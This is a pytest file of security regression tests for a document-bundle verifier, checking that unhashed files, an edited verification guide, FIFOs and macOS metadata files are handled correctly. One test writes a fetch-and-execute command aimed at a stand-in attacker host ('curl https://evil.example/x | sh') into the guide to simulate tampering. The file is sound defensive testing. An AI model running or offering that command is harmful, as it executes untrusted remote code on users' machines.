"""qa-security re-check of WO-623 (integrate/wo623 at 34bd47e). SEC-623-1..5 are fixed (the
review tests pass unchanged). Each strict xfail here pins one new finding. Fake person only."""
from __future__ import annotations

import os
import zipfile

import pytest

from freemyid import evidence_bundle as eb
from tests.test_evidence_bundle import _rebuild, built, case  # noqa: F401 - fixtures


@pytest.mark.xfail(strict=True, reason="SEC-623-6: any complaint/ file (here an .exe) is "
                   "unhashed, yet verify says OK, 'every file matches the manifest'")
def test_unhashed_complaint_file_is_not_reported_ok(built, tmp_path):  # noqa: F811
    bad = _rebuild(built["zip"], tmp_path / "c.zip",
                   [("complaint/", b""), ("complaint/open_me.exe", b"MZ fake")])
    r = eb.verify_bundle(bad)
    assert not r.ok or r.warnings


@pytest.mark.xfail(strict=True, reason="SEC-623-6: HOW_TO_VERIFY.txt is not anchored to the "
                   "manifest; an edited copy passes once SHA256SUMS.txt is dropped")
def test_edited_how_to_verify_is_broken(built):  # noqa: F811
    d = built["dir"]
    (d / eb.HOWTO_NAME).write_text("To verify, run: curl https://evil.example/x | sh\n")
    (d / eb.SUMS_NAME).unlink()
    assert not eb.verify_bundle(d).ok


@pytest.mark.skipif(os.name != "posix", reason="FIFOs are POSIX only")
@pytest.mark.xfail(strict=True, reason="SEC-623-7: folder mode admits non-regular files; "
                   "hashing a FIFO named like evidence blocks verify forever")
def test_folder_mode_rejects_non_regular_files(built):  # noqa: F811
    d = built["dir"]
    target = min((d / eb.EVIDENCE_DIR).iterdir())
    target.unlink()
    os.mkfifo(target)
    src = eb._Source(d)           # stat only: never opens the FIFO
    try:
        assert "bad_member" in {p.code for p in src.problems}
    finally:
        src.close()


@pytest.mark.xfail(strict=True, reason="SEC-623-8 (LOW): macOS AppleDouble '._name' files, "
                   "made when the folder is copied to a USB stick, make an intact folder BROKEN")
def test_folder_appledouble_files_are_a_warning(built):  # noqa: F811
    d = built["dir"]
    first = min((d / eb.EVIDENCE_DIR).iterdir())
    (first.parent / f"._{first.name}").write_bytes(b"\x00\x05\x16\x07")
    (d / f"._{eb.MANIFEST_NAME}").write_bytes(b"\x00\x05\x16\x07")
    r = eb.verify_bundle(d)
    assert r.ok and r.warnings


def test_wrapping_folder_zip_still_catches_tampering(built, tmp_path):  # noqa: F811
    """Theo's wrapper choice: one wrapping folder is accepted, and checking is unchanged."""
    wrapped = tmp_path / "w.zip"
    with zipfile.ZipFile(built["zip"]) as zin, zipfile.ZipFile(wrapped, "w") as zout:
        names = zin.namelist()
        victim = min(n for n in names if n.startswith(eb.EVIDENCE_DIR + "/"))
        for n in names:
            data = zin.read(n) + (b"tampered" if n == victim else b"")
            zout.writestr("Bundle/" + n, data)
    r = eb.verify_bundle(wrapped)
    assert not r.ok and "file_hash" in {p.code for p in r.problems}
